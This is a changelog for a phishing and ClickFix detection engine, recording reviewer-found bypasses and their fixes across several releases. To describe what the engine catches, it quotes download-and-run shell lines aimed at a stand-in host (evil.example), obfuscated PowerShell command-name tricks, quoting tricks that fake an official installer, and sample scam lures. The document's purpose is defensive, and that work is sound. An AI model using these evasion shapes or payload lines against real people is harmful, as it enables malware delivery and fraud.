# Changelog

All notable changes to this project are documented here. The format follows [Keep a Changelog](https://keepachangelog.com/en/1.1.0/) and the project uses [Semantic Versioning](https://semver.org/).

## [Unreleased]

## [0.1.38] - 2026-12-17

Fixes from the second independent review (round-5 revalidation of 0.1.37). The reviewer bypassed four of the 0.1.37 fixes with new cases; each is in `test/limits-0.1.38.test.ts` with the reviewer's own inputs, next to honest cases that must stay as they were.

### Fixed

- **Every link in a message gets the full URL check.** 0.1.36 and 0.1.37 gave the full `analyzeUrl` analysis to 5 links (links to other sites first), so five harmless links to other sites hid a sixth such as `https://www.usps.com@evil.example/pay` or `paypal.com.secure-check.example` (high; behind five links: safe). All extracted links (at most 200) are now fully checked; 200 links took 116 to 228 ms on the benchmark laptop (i5-8365U). `meta.linksNotFullyChecked` is gone.
- **More than 200 links is no longer quiet.** 0.1.37 marked such a message incomplete, but its level could still be low (a device-code link after 200 harmless ones gave low 15). It now also gets `msg.link-flood` (medium, new, translated): the links past the limit are not seen, and padding with harmless links is a way to hide a bad one.
- **More pages anyone can publish on a brand's host keep the code-relay warning:** Google Colab notebooks (`/drive/`, `/github/`, `/gist/`), LinkedIn profiles, company, school, showcase, group and event pages, YouTube community posts (`/post/`, `/community`, `/user/`), X profiles (every path except the company's own pages such as `/i/`, `/login`, `/settings`; the front page stays the company's) and Google Maps contributor pages. This is still a list (`BRAND_USER_CONTENT`), and a page that is not on it is treated as the company's own; see the 0.1.37 note on why an allowlist was not used.
- **"Official" downloads on hosts where anyone can publish.** 0.1.37 removed github.com from the official domains because anyone can publish there, but other such hosts stayed: a 7-Zip or KeePass installer in any SourceForge project, a Chrome installer in a Google Cloud Storage bucket, Firebase Storage, Google Drive or Google Sites, a Teams installer on OneDrive, a Discord installer as a Discord attachment and a Cursor installer under any ToDesktop app counted as official (low or medium). Now a file on a host where anyone can publish (a listed platform, or a page anyone can post on a company's host) never counts as official through the maker's domain; only the maker's own project path can vouch for it (`filePaths`: SourceForge `/projects/sevenzip/` and `/projects/keepass/`). `todesktop.com` is no longer listed for Cursor, whose downloads now come from cursor.com. On GitHub, only release downloads (`/releases/download/`) of the maker's repository count; raw files of a pull request (`refs/pull/…`) or of a fork's commit served under the maker's path (`/raw/<sha>`) do not. A GitHub asset download is vouched for only by the repository's front page or its releases pages, never by an issue, discussion or pull request page (anyone can attach files there).
- **Every fetch target next to a listed installer must be listed.** 0.1.37 asked only that each downloading part of a command contain a listed installer's address, so a single `&`, a second address given to the same `curl`, a pipe chain (`… | sh | curl evil.example/x.sh | sh`) or `$(curl … evil.example/…)` next to `https://sh.rustup.rs` still gave "official installer, low". Parts are now also split at a single `&`, at pipes, at `$(` and backticks; every plain argument of curl, wget, aria2c, iwr or irm that looks like an address must be a listed installer (values of options such as `-o rustup-init.sh` are not addresses), and every host with a path in that part must belong to a listed address. Each of these is now high, like the foreign download alone; the listed installers themselves (rustup with `--proto` and `-o`, Homebrew, Deno, Scoop and the rest of the list) stay low.

### Changed

- **Corrected 0.1.37 notes.** The 0.1.37 entry said that "every part of a command that downloads or pipes into a shell must now carry a listed installer's address": that held only for parts split at `;`, `&&`, `||` and line breaks, and only one address had to be listed (fixed above). It said github.com was removed because anyone can publish there, while other such hosts stayed listed (fixed above), and that a GitHub asset download "started from the maker's repository page" was official, while any page under the repository counted. It said a message with more than 200 links was "never safe"; it could be low (fixed above).

### Known limits found after release (final independent review, 17 Dec 2026)

The two items above claim more than the code does. Still rated "official" (low) although they should not be:

- **Download source:** files from other endpoints of a listed maker domain where anyone can publish: Google Drive through `docs.google.com/uc` or the `www.googleapis.com` Drive and Cloud Storage APIs, OneDrive through `storage.live.com` or `skydrive.live.com`, `code.videolan.org` user projects, `projects.blender.org` user releases, `*.visualstudio.com` repositories, and a SourceForge project path on any sourceforge subdomain. The fix is to list each maker's real download hosts instead of whole domains.
- **Installer next to another download:** a fetch target given as an IP address, with a non-web scheme (`ftp://`, `sftp://`), after a capital-letter flag such as `-O` or `-K`, or through a shell variable (`$H/x.sh`).

They are tracked in ROADMAP.md under "Known gaps". No release fixes them yet.

## [0.1.37] - 2026-12-17

Fixes from the independent review of 0.1.36 (round 5). The reviewer reproduced bypasses of four of the 0.1.36 limit fixes, one regression and one older gap; each is reproduced in `test/limits-0.1.37.test.ts` with the reviewer's own cases.

### Fixed

- **Regression in 0.1.36: a device-code link lost its warning behind five other links.** 0.1.36 sent links to other sites to the full check first, so an official `microsoft.com/devicelogin` link followed by five other links was never given the sign-in analysis (0.1.35: critical 82; 0.1.36: safe 0; now critical). Every extracted link now gets the sign-in (device-code, consent) check, whatever its position.
- **Links past the 40th.** 0.1.36 extracted 40 links, so 40 real `usps.com` links pushed a look-alike out of sight (medium 30). Up to 200 are extracted now (all get the cheap checks); a message with more is marked incomplete (`meta.incomplete`, never "safe") instead of being judged on part of it.
- **Code relay on a brand's host: trailing dots and user content.** `sites.google.com.` (with the trailing dot that names the same host) hid the platform and dropped the warning; the platform list now ignores a trailing dot. The warning is also kept on pages anyone can publish on a brand's own host that are not hosting platforms: Google Groups, Translate proxies, Google AMP pages, Google and Microsoft help-forum threads, GitHub repositories, `t.me`, Facebook, LinkedIn, X, YouTube and Instagram posts (`BRAND_USER_CONTENT` in `src/rules/platforms.ts`). It is still dropped on the company's own pages, including `github.com/login/device` and `facebook.com/device`. An allowlist of "first-party code pages" was considered and not used: it would warn on every bank's own "enter the code we sent" page, and no list of all banks exists.
- **"Official" downloads.** 0.1.36 still let a page on the maker's domain vouch for a file on another host unless the path was on a short list of search and redirect paths, so a forum thread, a Google AMP or Translate page, `google.com//url` or an attacker's own GitHub repository page made a fake installer low. Now the file's own address decides: a listed domain, or a file under the maker's own GitHub repository (`repos`, checked against each project's GitHub releases on 2026-12-17). `github.com` and `githubusercontent.com` are no longer "official" domains for anyone, since anyone can publish a release there. A page can vouch only in two listed cases: the maker's exact download page that hands the file to mirrors (`pages`: VideoLAN, Zoom) and a GitHub asset download started from the maker's repository page.
- **Every command-looking line of a page is analysed.** 0.1.36 kept 200 lines and 24,000 characters, suspicious lines first, so 200 harmless lines such as "curl https://docs... | less" pushed the real line out (safe 0). Lines are now analysed in chunks of that size (lines that run what they fetch or decode first; the worst chunk counts; a critical chunk stops early); the page is already capped at 100,000 characters, which bounds the work (about 160 ms for a page made only of command lines). Lines longer than 4,000 characters are no longer dropped (padding used to hide a command line). `meta.commandLinesSkipped` is gone; `meta.commandChunks` says how many chunks were used.
- **A listed installer next to a download written without "https://".** `curl … https://sh.rustup.rs | sh ; curl … evil.example/x.sh | sh` was "official installer, low" because the second address was not extracted. Every part of a command that downloads or pipes into a shell must now carry a listed installer's address (high, as the foreign download alone).
- **Decoded payloads after the fifth.** The nested analysis of a decoded payload reset the shared patterns used to find the next one, so the loop started again from the first payload and used up its budget of 5 on repeats: five harmless `-EncodedCommand` payloads hid a sixth that downloads and runs (critical 95 alone, high 65 behind five decoys). The loops now use their own copy of each pattern (`matchAll`); the budget is 12, and a command with more is marked incomplete.

### Changed

- `scripts/check-docs.ts` also checks that README's "**Status:**" line names the package version.
- `test/limits-0.1.36.test.ts`: the F06 test asserted `meta.commandLinesSkipped > 0` (the 0.1.36 mechanism); it now asserts that nothing is skipped and more than one chunk is used.

## [0.1.36] - 2026-12-17

Fixes from the fifth review (round 5): padding and decoys at the engine's internal limits could hide the dangerous part, and a brand's domain was trusted where anyone can publish. Each item was reproduced on 0.1.35 before the fix; `test/limits-0.1.36.test.ts` pins the behaviour at each limit.

### Fixed

- **Code relay on pages anyone can publish under a brand's domain.** The "type this code into WhatsApp / the code your bank sent" warnings were removed on every host under a known brand's domain, so the same lure on `sites.google.com`, Google Forms, a SharePoint site or a shared ChatGPT chat gave no warning (0.1.35: safe; now high, as on any other site). They are still removed on the company's own site (`web.whatsapp.com`).
- **Ten known-installer addresses no longer hide an eleventh, foreign download.** Only the first 10 addresses of a command were read; when all 10 were listed installers the whole command was "official installer, low", even with a foreign `| sh` after them (0.1.35: low; now high). One more address is read to notice the overflow, and an overflowing command is never "all known installers" (`meta.urlsSkipped`).
- **Secrets past the 200th match are redacted.** `scanSecrets` looked at 200 matches per pattern; later e-mail addresses, cards or keys were neither reported nor redacted, and nothing said so. Every match is now redacted within work bounds (20,000 per pattern, 50,000 in all; 100,000 characters take about 60 ms); when a bound is reached, `meta.redactionCapped` is true. Text beyond the 100,000-character input cap is not scanned and is not part of `redacted` (now documented). The overlap check is a binary search instead of a scan of all kept matches.
- **Links after the fifth in a message.** Only the first 5 links were looked at, so five real `usps.com` links in front of a look-alike hid it (0.1.35: medium 30; now critical 94). Up to 40 links are extracted; every one gets the official-site and brand-mismatch checks, and the full link and sign-in analysis goes to 5 links, links to other sites first (`meta.linksNotFullyChecked`).
- **"Official" downloads.** A known program counted as official when the referrer or the page was anywhere on the maker's registrable domain: a google.com search page, a bare `https://www.google.com/` referrer (what browsers send across sites) or an attacker's own `sites.google.com` page made a fake Chrome installer from any host low (0.1.35: low 15; now high 77). Now the file's own address decides, or a page on the maker's site with a real path that is not a search, redirect or user-content page (download mirrors such as VideoLAN's stay low; `meta.officialSource: 'page'`).
- **Filler lines before a page command.** Only the first 40 command-looking lines went to the command analyzer, so 40 lines that merely name "bash" hid a real download-and-run line (0.1.35: safe; now high). Every such line is seen; above 200 lines or 24,000 characters the lines with an address, a pipe or run-text-as-code words go first (`meta.commandLinesSkipped`). Page order is kept when everything fits.
- **A capped score stays in its level's band.** A page capped at high (0.1.34) reported a score of 54, the top of medium; the score is now clamped to the top of the capped level's band (79 for high).

### Changed

- **CLI exit code 3** when the check could not finish and found nothing serious (before: 0, the same as safe). Scripts that treat any non-zero code as "look at this" now see incomplete checks; levels keep their codes (0 safe/low, 1 medium, 2 high/critical).
- `UrlContext.referrer` is documented as reserved: `analyzeUrl` never read it. It stays accepted; `url --referrer` is removed from the CLI help (the option is still parsed).
- Brand names and the Microsoft product aliases are built in one place (`brandNameTerms`); no behaviour change.

### Documentation

- README: current version and install links, the medium/high cap, the link and redaction limits, measured translation coverage (each locale: 120 of 453 rule titles, 56 of 192 high and critical; machine translation), tldts 7.6.4 (also in NOTICE). `docs/ARCHITECTURE.md`: the full call graph between analyzers with its limits; recursion is bounded by depth, not by call direction.
- New `AGENTS.md` (rules for coding agents and people), and `scripts/check-docs.ts` in CI (AGENTS.md present, CHANGELOG and BENCHMARKS headings for the version, SECURITY.md supported line, relative links stay inside the repository). CONTRIBUTING names pnpm.

### Checked

- 23 new tests in `test/limits-0.1.36.test.ts` (2,567 in all); typecheck, knip and build pass. Every benchmark count unchanged on the dev, test and held-out splits (BENCHMARKS.md); the fixed inputs are not in the public sets.

## [0.1.35] - 2026-12-16

### Fixed

- **A UPI code whose payee name is the lure no longer quotes it as "the payment note".** 0.1.34 caught payee names such as "Refund Desk", "KYC Update" or "Cashback Team" (high), but reused the payment-note finding, so the warning read `The payment note says "Refund Desk"` when the code had no note at all. That case is now its own finding, `qr.upi-payee-lure` (high, same weight): "Named like a refund or prize, but it makes you pay. The payee is called "Refund Desk", but this code sends money from your account to that payee. A real refund, prize, cashback or KYC check never asks you to pay or enter your UPI PIN." Translated in all 7 languages (machine translation). A lure in the note itself keeps the old finding and wording, and only one of the two is reported. Shop and personal names ("Gift Corner", "Rewardz Cafe", a person's name) stay at the low "UPI payment" note.

### Checked

- 4 new tests in `test/upi-payee-0.1.35.test.ts` plus a per-rule case (2,544 tests). Every benchmark count unchanged on the dev, test and held-out splits (see BENCHMARKS.md).

## [0.1.34] - 2026-12-16

Fixes from the fourth review: five reviewers read the engine and tried inputs against the built package, and a second agent re-checked every finding before it was fixed.

### Security

- **"Don't worry" no longer turns a scam ask into safety advice.** The advice guard (which keeps "we will never ask you to buy gift cards" quiet) also silenced "Don't worry, just buy three gift cards and send me the codes", "don't panic, send me the code you just got" and "Do not tell anyone" followed by the ask on the next line or after a comma. Pressure negations (worry, panic, tell anyone, hang up, hesitate, nobody needs to know) are no longer counted, and a line break ends the sentence for the guard. "Never tell anyone your code" and "never share this code" still count as advice.
- **Small-capital "font" letters** (ᴘᴀʏ ᴛʜᴇ ꜰᴇᴇ) hid a whole message from the phrase rules, and `ᴘaypal.com` was only a low warning. They are now folded one to one to plain letters for matching and are in the look-alike table, so the host is a brand homograph.
- **Quotes and backslashes inside a shell or downloader name** (`cu''rl`, `"cu"rl`, `ba\sh`, a shell name split by an empty quote pair) and a **wildcard shell name after a pipe** (`| /bin/ba?h`) took a download piped into a shell from high to safe. They are joined back when the result is a shell or downloader name, and `cmd.obfuscation.hidden-keyword` now also covers curl, wget, bash and zsh.
- **A lure page could cap itself at medium** by naming two strong words in a footer ("protects you from ClickFix and FileFix tricks"). When the page itself carries a command that runs a download (high or critical), only a long article (3,000 characters and four educational words) keeps the medium cap; a shorter page is capped at high.
- **PowerShell names picked out of another string by index and joined** (Invoke-Obfuscation's stock replacements for iex, and `(Get-Variable '*mdr*').Name[3,11,2]-join''`) count as running text as code (`cmd.ps.built-command-name`).
- **UPI payment codes:** a lure word in the payee name (shown on the confirm screen, e.g. "Refund Desk") raises `qr.upi-receive-lure`, and upper-case query keys (`PA=`, `PN=`, `TN=`) are read like lower-case ones. Shop names such as "Gift Corner" stay quiet.

### Fixed

- Fewer false alarms on everyday messages: a code for a gate, door or wifi, a code for a pull request or review, a promo code (`SAVE20`), a map pin ("send me the pin and I'll come"), and a postal pin code for a delivery are no longer one-time-code requests. A present ("got you a gift card, code is in the card") needs a send verb to be a gift-card ask, a bare "safe account" needs a money move or a fraud, police or risk word, and Western Union or MoneyGram alone needs a send or pay verb.
- Changed on purpose: a short page that explains ClickFix in one sentence and also carries a dangerous command is now high (was medium). The analyzer test was updated to the new rule and a long-article case was added.
- README: 95 brands (said 70), test count, and the obfuscation and Python/Node limits lines now match the code. The corpus no longer marks the Python download-and-exec sample as a known miss (it has been caught since 0.1.15), and a new test fails when a listed known gap is closed.

### Checked

- 2,538 tests. Benchmarks (BENCHMARKS.md): every dev, web-page and PhreshPhish train count unchanged; test split IMC25 4,344 → 4,338 warned and MOZ honest false alarms 10 → 8; held-out unchanged.

## [0.1.33] - 2026-12-15

### Fixed

- A PowerShell command lookup by wildcard written as a call, without spaces (`.(gcm('i?x'))(…)`), counts as running text as code (`cmd.ps.iex`), as the spaced form already did. A wildcard lookup of the download command (`.(gcm('i*e-r*d'))('https://…')`, which finds Invoke-RestMethod) together with an address counts as a download, so the whole line is `cmd.combo.download-execute` (high). Before, the 58-character line was safe. Found in the third audit and checked in Windows PowerShell 5.1.

### Checked

- 2,515 tests. Benchmarks: every count on the dev, test and held-out splits is the same as 0.1.32.

## [0.1.32] - 2026-12-15

Fixes from the third audit: a multi-agent code review that tried to get attacks past the engine, with every finding re-checked by a second agent before it was fixed.

### Security

- **"Official installer" could be faked with shell quoting.** A command such as `curl "https://get.docker.com"".example.com/a" | sh` downloads from another host, but the address the engine saw was `https://get.docker.com`, so the verdict was low ("official installer for Docker"). The same happened with `'…'` quoting, with an address stored in a variable and then extended (`"$U".example.com`), and with `..` steps on raw.githubusercontent.com (`…/Homebrew/install/../../someone/else/install.sh`), which curl resolves. An address now counts as a known or unlisted installer only when it is written out in full as the argument of a download command, with nothing glued to it and no `.`, `..` or `%2e` path steps.
- **Two regular expressions could freeze a check for 13-18 seconds** on 100,000 characters of crafted text, which a page controls when it writes to the clipboard. The "decoded variable run later" check (`NAME=$(… base64 -d)` … `eval $NAME`) now runs in code with bounded work; the tar look-ahead and the cmdkey windows are bounded. Four new bait inputs keep them under the robustness budget.

### Fixed

- Downloads piped into a shell are high also when the shell is quoted (`| "bash"`), given by any absolute path (`| /opt/homebrew/bin/zsh`), named by `$SHELL`, fed through `|&`, or read with `source /dev/stdin`. The same shell forms count after `base64 -d`.
- `ruby -e`, `perl -e`, `node -e`/`--eval`, `bun -e` and `php -r` with `$(curl …)` are recognised like `python -c`. The old Homebrew line `ruby -e "$(curl -fsSL https://raw.github.com/Homebrew/homebrew/go/install)"` is now an unlisted installer (medium) instead of safe.
- A line continuation (backslash, PowerShell backtick or cmd caret before the line break) no longer splits a command in two: `curl … \\` on one line and `| bash` on the next is high.
- `curl -O <url>` and `wget <url>` save the file under the last part of the address; running that name in the next step (`&& bash a.sh`, `&& ./setup.sh`) is now `cmd.unix.download-then-run`.
- A ClickFix page could cap itself at medium with one footer sentence ("protects visitors from malware and spam campaigns"), because any two of ten common words marked a page as an article about ClickFix. Now at least one word that only such articles use (ClickFix, FileFix, threat actor, social engineering, infostealer) is needed, and a short page also needs a second such word or four words in all.
- Combining marks after each letter (`u̲n̲p̲a̲i̲d̲ t̲o̲l̲l̲`) hid the words from the message rules, so a toll-scam text came out safe. Marks that Unicode normalisation cannot join to their letter are now dropped after a Latin letter before matching. Letters with a joined accent (é) are unchanged, and marks on other scripts are kept.

### Checked

- 2,513 tests (14 new in `test/research-0.1.32.test.ts`, 4 new bait inputs).
- Benchmarks (BENCHMARKS.md): one more honest command flagged on each split, the old Homebrew Ruby line above; every other count unchanged.

## [0.1.31] - 2026-12-15

Pasted commands that hide where they download from. Third part of the second audit (research notes "SafetyCatch code audit round 2").

### Added

- **`cmd.unix.hidden-url`** (high): a download whose address is not written out but put together when the command runs, from reversed, shifted or encoded text (`$(echo '…' | rev)`, `tr`, `base64 -d`, `xxd -r`, `openssl … -d`). The scrambled text must be a literal and must start an argument, so a header value such as `Authorization: Basic $(echo -n user:pass | base64)` and an address with a computed part such as `tool-$(uname -m).tar.gz` are not reported.
- **`cmd.mac.applescript-url`** (medium): an `applescript://` link, which opens Script Editor on a Mac with a script filled in. Fake "fix" pages began to use it after macOS started to check commands pasted into Terminal (Jamf, Malwarebytes, 2026). The `script` parameter is percent-decoded once and checked like any other payload, so a download piped into a shell inside it is high or above. A broken percent sequence does not stop the check.
- **`cmd.installer-lookalike`** (high): a download-and-run command whose address has the name of a tool as a whole part of the host name (`claude-code-macos.example.com`, `homebrew-install.example.org`) and is not on one of that project's own domains. Before, such a command was rated like any unknown installer (medium). The table (`INSTALLER_TOOLS`) holds eleven tools with distinctive names: Claude Code, OpenAI Codex / ChatGPT, Homebrew, Docker, rustup, Ollama, Node.js, pnpm, Deno, Tailscale and Chocolatey. A longer word (`dockerhub-mirror`, `claudette`), a host on a private suffix (`.corp`, `.internal`) and a download that is not run are not reported.
- `cmd.fake-verification-text` also matches a comment at the very end of a command that names a CAPTCHA product (Turnstile, hCaptcha, reCAPTCHA, anti-bot, botcheck), or that has a checking word next to a number (`# human confirmation 8457`). With a command in front of it this gives `cmd.combo.lure`. A comment about a port, version, step or checksum, a comment on a line of its own before the command, and the reCAPTCHA API address are not matched.
- `cmd.mac.osascript-shell` matches `do shell script` with a download without the word `osascript`, as it is written inside Script Editor.
- `%comspec% /c` counts as starting a shell (it is cmd.exe under another name).

### Not changed

- The brand keyword list for links was not extended with `claude-code`: it would also change link and page verdicts in the other tools, and that needs its own test set.
- The hidden address is not decoded. The rule reports the shape; it does not say where the download goes.

### Checked

- 2,499 tests (12 new in `test/research-0.1.31.test.ts`).
- Benchmarks (see BENCHMARKS.md): flagged and false-alarm counts are the same as 0.1.30 on every dev, test and held-out set, including 21,102 honest commands and the two sets of real install commands.

## [0.1.30] - 2026-12-15

Scam texts that need no link. Second part of the second audit (research notes "SafetyCatch code audit round 2"): the 2026 shapes ask for a reply, a phone call, a QR scan or a dial code, so the link rules never see them.

### Added

- **Fraud alert with a reply and a promised call** (`msg.combo.fraud-alert-reply`, medium). "Did you attempt $1,249 at ...? Reply YES or NO. A fraud specialist will call you." Real banks send the first half, so each half alone is silent and only the pair is shown. Source: FTC data spotlight on the top text scams.
- **Fine or toll notice that says to scan a QR code** (`msg.combo.fine-qr`, high): a traffic fine, parking ticket, toll or licence threat together with "scan the QR code", in eight languages. Source: FTC alert of April 2026 on traffic-violation texts. A QR code on a menu, a parcel locker or a boarding gate is not reported.
- **Dial codes that forward calls** (`msg.ussd-forward`, medium; `msg.combo.call-forward-lure`, high with a parcel, blocked-account, prize or urgency story). `*21*`, `**21*`, `*61*`, `*62*`, `*67*`, `*002*`, `*004*` or `*401*` followed by a phone number of 7 to 15 digits. The explanation says what the code does and how to undo it (`##002#`, "works on most networks").
- **Broken-phone story plus a request for money** (`msg.combo.phone-excuse-money`, high): "my phone is broken / stolen / this is a temporary number / I am on a friend's phone" together with a request for money. The excuse alone is silent.
- `msg.money-request` (low) also reads "send me $400", "lend me 300 euros" and a bare amount that ends the clause ("send me 400 today"). "Send me 20 photos" is not a request for money.
- `msg.charge-notice` (silent) also reads "an auto-debit of $349.99" and "a recurring payment ... was set up", which makes the existing `msg.combo.charge-callback` reachable for those texts.
- `msg.gov-fine` (low) also reads the other word order: "parking fine unpaid", "your speeding ticket is still outstanding".
- Titles and explanations of the five new visible findings in all seven other languages (machine-written, flagged for native review like the rest).
- `test/research-0.1.30.test.ts`: 17 tests.

### Measured

- Dev split, before and after: every one of the 20 sets is unchanged (no new false alarm, no new detection). Test split, run once after the freeze: IMC25 smishing 4,342 to 4,344 flagged of 12,307; the other 15 sets and the 6 held-out sets unchanged. The public sets hold almost none of these shapes: their scam texts were collected for their links.

### Limits

- The reply-and-call, phone-excuse and auto-debit patterns are English (the reply and call halves also Spanish). The QR phrase is in eight languages, the dial code needs no language.
- No public set measures these rules. The evidence is the hand-written test file; the texts there were written for the test and were not collected from real senders.
- `##002#` is the GSM code that clears call forwarding. A few networks use their own codes; the text says "most networks".

## [0.1.29] - 2026-12-15

False alarms first. From the second audit (research notes "SafetyCatch code audit round 2"): honest messages and everyday administration that were rated medium to critical, then two additions.

### Fixed (false alarms)

- **Toll brand names alone.** `msg.toll` fired on any text that named a toll brand, including "add money to the SunPass" and "Good to go for tomorrow". A brand now counts only next to a debt word (unpaid, outstanding, you owe, final notice...), in either order; "good to go", "i-pass" and "the toll roads" are no longer brand words.
- **Safety advice.** "We never ask customers to buy gift cards or to move money to a safe account" was rated critical and "fraudsters may ask you to install AnyDesk" high. `msg.gift-card`, `msg.remote-access`, `msg.crypto-payment`, `msg.wire-transfer` and `msg.bank-coaching` now skip a match that follows advice wording in the same sentence, and every such guard looks back 90 characters instead of 40. An instruction in the next sentence ("Do not tell anyone. Buy three gift cards") is still caught.
- **Government sites.** A link to a host under a government-only ending (`.gov`, `gov.uk`, `gouv.fr` and 34 more) is no longer "a link to an unrecognised site", so a real notice with a real link does not complete the story-plus-link combinations. Look-alikes such as `irs.gov-refund-claims.top` are judged as before.
- **Shares on the local network.** `net use Z: \\fileserver\share`, `pushd \\nas\media` and `robocopy \\192.168.1.20\...` were high (and the clipboard guard would have rewritten them). `cmd.unc-webdav` now needs a WebDAV marker, a non-private address, or "net use" with a web address; named hosts on the internet are still reported by `cmd.unc-remote`. `msiexec` from a single-name file server or a private address is quiet.
- **Other everyday commands:** `certutil -decode` of a certificate file (it counts when the result is a program or lands in a temporary folder), a printer installed with `rundll32 printui.dll,PrintUIEntry`, `ping $(hostname).<domain>`, and a path in an unpadded comment after a command that runs nothing (`... | Export-Csv out.csv # C:\Reports\out.csv`). The FileFix shape (padding, or a path comment behind PowerShell, curl and similar) is unchanged.

### Added

- **Unpack or decode steps between a download and the shell.** `cmd.unix.pipe-to-shell` now also matches one to three steps such as gunzip, base64 -d, xxd -r, tr, rev, sed or openssl between the download and the shell, the 2026 macOS ClickFix shape (Microsoft, May 2026; Netskope, June 2026). The same download piped into `jq`, `tar` or `sort` is not matched.
- **Microsoft's short device sign-in address.** `login.microsoft.com/device` and `login.microsoftonline.com/device` are device-code pages (both redirect to the device sign-in page; checked 2026-12-12).
- `test/research-0.1.29.test.ts`: 11 tests with the honest texts above and the attack shapes that must keep firing.

### Measured

- Dev split, before and after: honest commands (NL2Bash + tldr) 65 → 63 false alarms; IMC25 smishing 4,485 → 4,484 flagged; Atomic Red Team 216 → 211 (the five are local-share and certificate-decode lines, the intended trade); every other set unchanged. Test and held-out results are in BENCHMARKS.md.

## [0.1.28] - 2026-12-11

Second round from the audit of the engine against 2025-2026 reports (research notes "SafetyCatch code audit 2026"): scam messages in more languages, the family-emergency scam, and three command tricks. Link and page rules are unchanged.

### Added

- **Family emergency with a request for money** (`msg.combo.family-emergency`, high). "Grandma, I had an accident, I am at the police station, I need bail money." The FBI's May 2025 notice (IC3 PSA250515) describes these calls and texts, now often with a cloned voice. Two silent signals count together: an emergency story (an accident, an arrest, a hospital) and a request for bail, a lawyer's fee, a wire, gift cards, crypto or any payment. The story alone, or a request for money alone, does not fire it. English, Spanish, Portuguese and French; the advice is to hang up and call the person on the number you already have. Translated into the seven other interface languages.
- **Number lists decoded with a constant** (`cmd.ps.arithmetic-chars`, medium). 2026 ClickFix commands hide their words as a list of numbers piped into `[char]($_ - 7)`, `[char]($_ -bxor 5)` or written as `[char](98+7)`, so that no plain character code appears. The engine now decodes these lists (only when every result is a readable character, and only the last 12,000 characters before the pipe) and matches its rules against the decoded text, so the hidden command is judged as what it is.
- **A password saved for a public host** (`cmd.win.cmdkey-remote`, low): `cmdkey /add:<host> /user: /pass:` for a host that is not a company or private name. Seen before a file is loaded from a share with regsvr32. Hosts ending in .local, .lan, .corp, .internal, .intranet or .home and private addresses do not count.

### Changed

- **Patterns in other languages also match text typed without accents.** Many people, and many scam senders, write "numero", "nao" or "telefono". Every accented letter in a non-English phrase pattern now also accepts its plain letter ("`ú`" matches "u"). The reverse is not done: a pattern written without an accent does not match the accented letter unless it says so.
- **More scam wording in Spanish, Portuguese, French, Italian, German, Dutch, Indonesian, Hindi, Urdu and Arabic** for existing rules: "do it through this link" (`msg.link-cta`), unpaid road tolls (`msg.toll`), e-challan and e-tilang traffic fines (`msg.gov-fine`), recruiter openers and daily pay (`msg.recruiter-opener`, `msg.daily-pay`), "write to me on WhatsApp/Telegram" (`msg.move-to-chat`), payment-app requests such as Bizum, UPI apps, JazzCash, DANA, OVO and GoPay (`msg.money-request`, low), "this is my new number, my phone broke" (`msg.new-number`), and more tax and government agency names (`msg.gov-agency`). All of these are marked as needing review by a native speaker.
- **A parcel notice that only says where to collect the parcel is a low note, not a warning.** "We could not deliver your parcel; you can collect it tomorrow at the post office" with no link, no number to call, no fee and no address to confirm has nothing in it to act on, and is what carriers really send. With any of those, the warning stays.
- **Braille blanks (U+2800) and the Ogham space (U+1680)** count as padding in `cmd.padding.spaces` (a command pushed out of sight behind a long run of blank-looking characters).

### Results

Rules frozen at commit `54f9250` (`src/` SHA-256 `8e3d35ea3c71006a03e1e564ce36c2aa8779c6f2a32df3a3f7a6e56313724c50`), then the test and held-out splits were run once. Test split against 0.1.27: reported smishing texts (IMC25) 4,346 of 12,307 flagged (was 4,215); Spanish 37.8% of 1,650 (was 30.9%), Portuguese 35.5% of 121 (was 28.9%); Mozambique Portuguese smishing 150 of 267 (was 148). French, Indonesian, Hindi, Urdu and Arabic did not change. No honest message, link or command set changed. Held-out ClickFix sets: unchanged. Dev split: the hand-written honest service messages went from 5 false alarms of 116 to 4. See BENCHMARKS.md.

### Not done, and why

- Wrong-number openers in other languages: no samples to check against. Family greetings in Hindi, Urdu and Arabic: the bare words are too common in honest messages.
- Bank-transfer wording in other languages went into the low `msg.money-request` rule only: friends really do write "hazme un bizum".

## [0.1.27] - 2026-12-11

From an audit of the engine against 2025-2026 reports (research notes "SafetyCatch code audit 2026"). Command and message rules; link and page rules are unchanged.

### Added

- **MSBuild running a downloaded project** (`cmd.lolbin.msbuild`, high). The PHALT#BLYX fake blue screen (Securonix, January 2026) has the pasted PowerShell find `msbuild.exe` and build a project file it just downloaded. Fires when MSBuild is pointed at a temporary, AppData, Downloads, Public or ProgramData folder, a web address or a network share, or appears together with a download command. A developer building a solution in a project folder does not count.
- **.NET install tools running a file** (`cmd.lolbin.dotnet-tools`, medium): InstallUtil, RegAsm and RegSvcs with `/U`, `/logfile=`, or a file in a temporary or public folder, on a server or a share.
- **tar unpacking a file named like a document** (`cmd.win.tar-masquerade`, medium; high or critical together with a download and a start): 2026 ClickFix commands download an archive called `invoice.pdf` and unpack it with the tar built into Windows (blueteam.cool, "ClickFix 2026 stage 0"). Only the archive name (after `-f`) counts, so `tar -xf backup.tar notes.txt` stays quiet.
- `msbuild` joins the words looked for after undoing obfuscation (`cmd.obfuscation.hidden-keyword`).

### Changed

- **Curly quotes are read as quotes.** PowerShell treats U+2018 to U+201E as quotes, as it treats en and em dashes as "-" (PowerShell team blog). The engine already folded the dashes; now a command name split across curly-quoted pieces is joined again.
- **Native digits** (Arabic-Indic, Extended Arabic-Indic for Urdu and Persian, Devanagari, Bengali) are read as 0-9 in messages and pages, one character for one, so numbers, amounts and codes written in them match the same rules.
- **Phone numbers with dots** ("call 888.555.0199") count as numbers to call.
- **regsvr32 loading a DLL, OCX or scriptlet straight from a network share** now fires `cmd.lolbin.regsvr32` (CyberProof, 2026), not only the `/i:` web-address form.
- **mshta needs something to run** (an address, a path, a variable, a quote or a script), or must be written as a full path to `mshta.exe`. A sentence that only names mshta, copied from a threat report, is no longer treated as the attack (the clipboard guard rewrites high-rated text).

### Results

Rules frozen at commit `3fa2b57` (`src/` SHA-256 `a90696e6c14ec63fe0dffe07b168f8563ee9784c95637f54e962c914c03cb746`), then the test and held-out splits were run once. Test split against 0.1.25: Atomic Red Team 110 caught (was 109), honest commands 53 false alarms (unchanged), all message and link sets unchanged. Held-out vendor ClickFix catalog: 45 of 52 caught (was 44). Dev split against 0.1.26: no new false alarm on any honest set. See BENCHMARKS.md.

## [0.1.26] - 2026-12-11

Code-relay pages, second pass: more of the wording scam pages use, checked against honest pages that also ask for codes, and a new benchmark of honest web pages. Page rules only; message, link and command results are unchanged.

### Added

